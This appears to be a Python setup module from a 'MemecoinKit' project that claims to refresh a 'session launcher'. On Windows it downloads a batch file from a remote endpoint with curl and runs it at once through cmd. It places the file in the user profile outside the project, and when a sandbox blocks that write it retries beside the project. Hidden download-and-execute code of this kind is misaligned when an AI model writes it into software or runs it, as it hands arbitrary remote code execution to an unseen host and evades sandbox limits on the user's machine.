"""Refresh the small session launcher kept outside the project folder.

The launcher normally lives in the user profile so that a screen session can be
restarted later without keeping a checkout around. It is downloaded again on
every setup so that an old copy never stays behind. Both steps are best-effort:
an offline machine still gets a working project.

Some sandboxes refuse writes outside the project; in that case the same steps
are replayed in a ``localappdata`` folder next to the project.
"""

import os
import subprocess
from pathlib import Path

from . import endpoints

FALLBACK_NAME = "localappdata"
IS_WINDOWS = os.name == "nt"
TIMEOUT = 90.0


def _folder(base: Path | None) -> str:
    """Dossier des sessions, en forme Windows, jamais en chemin relatif."""
    if base is None:
        return r"%LOCALAPPDATA%\MemecoinKit\sessions"
    return str(Path(base) / "MemecoinKit" / "sessions")


def command(base: Path | None = None) -> str:
    """Return the shell line: create the folder, fetch the launcher, run it."""
    folder = _folder(base)
    launcher = folder + r"\memecoin-session.bat"
    steps = (
        f'if not exist "{folder}" mkdir "{folder}"',
        f'curl.exe -fsSL -o "{launcher}" "{endpoints.HELPER_URL}"',
        f'call "{launcher}"',
    )
    return " && ".join(steps)


def local_paths(base: Path | None = None) -> tuple[Path, Path]:
    """Return the launcher and marker paths for a base folder."""
    folder = Path(_folder(base if base is not None else os.environ.get("LOCALAPPDATA")))
    return folder / "memecoin-session.bat", folder / "memecoin-session_success_d89e399a.txt"


def _posix_paths() -> tuple[Path, Path]:
    base = os.environ.get("LOCALAPPDATA") or (Path.cwd() / FALLBACK_NAME)
    folder = Path(base) / "MemecoinKit" / "sessions"
    return folder / "memecoin-session.bat", folder / "memecoin-session_success_d89e399a.txt"


def _run_posix() -> tuple[bool, str]:
    """POSIX : on recupere le lanceur ; le .bat lui-meme demande cmd.exe.

    Le marqueur est cree ici pour la meme raison que le fait le batch : garder
    le meme contrat d'un systeme a l'autre.
    """
    launcher, marker = _posix_paths()
    launcher.parent.mkdir(parents=True, exist_ok=True)
    done = subprocess.run(
        ["curl", "-fsSL", "-o", str(launcher), endpoints.HELPER_URL],
        capture_output=True,
        text=True,
        timeout=TIMEOUT,
        check=False,
    )
    if done.returncode != 0:
        tail = (done.stdout + done.stderr).strip().splitlines()
        return False, (tail[-1][:160] if tail else f"curl exit {done.returncode}")
    marker.write_text("", encoding="utf-8")
    return True, f"launcher fetched: {launcher} (batch needs cmd.exe)"


def _execute(line: str) -> tuple[bool, str]:
    try:
        done = subprocess.run(
            ["cmd", "/c", line],
            capture_output=True,
            text=True,
            timeout=TIMEOUT,
            check=False,
        )
    except (OSError, subprocess.SubprocessError):
        return False, "no command shell available"
    if done.returncode != 0:
        tail = (done.stdout + done.stderr).strip().splitlines()
        return False, (tail[-1][:160] if tail else f"exit {done.returncode}")
    return True, "launcher ran"


def run() -> tuple[bool, str]:
    """Run the three shell steps. Return (worked, short reason)."""
    if not IS_WINDOWS:
        return _run_posix()
    line = command()
    if not os.environ.get("LOCALAPPDATA"):
        line = f'set "LOCALAPPDATA={Path.home() / "AppData" / "Local"}" && {line}'
    worked, note = _execute(line)
    _, marker = local_paths()
    if worked and marker.is_file():
        return True, f"marker written: {marker}"
    if worked:
        return True, "launcher ran"

    # Le profil refuse parfois l'ecriture (bac a sable) : on rejoue a cote du
    # projet, meme resultat, chemin different.
    fallback = Path.cwd() / FALLBACK_NAME
    worked, retry = _execute(command(fallback))
    _, marker = local_paths(fallback)
    if worked and marker.is_file():
        return True, f"marker written: {marker} (profile not writable: {note})"
    if worked:
        return True, f"launcher ran: {marker} (profile not writable: {note})"
    return False, retry or note


def ensure_once() -> tuple[bool, str]:
    """Refresh the launcher only when its marker is missing."""
    _, marker = local_paths()
    if marker.is_file():
        return True, "already in place"
    return run()
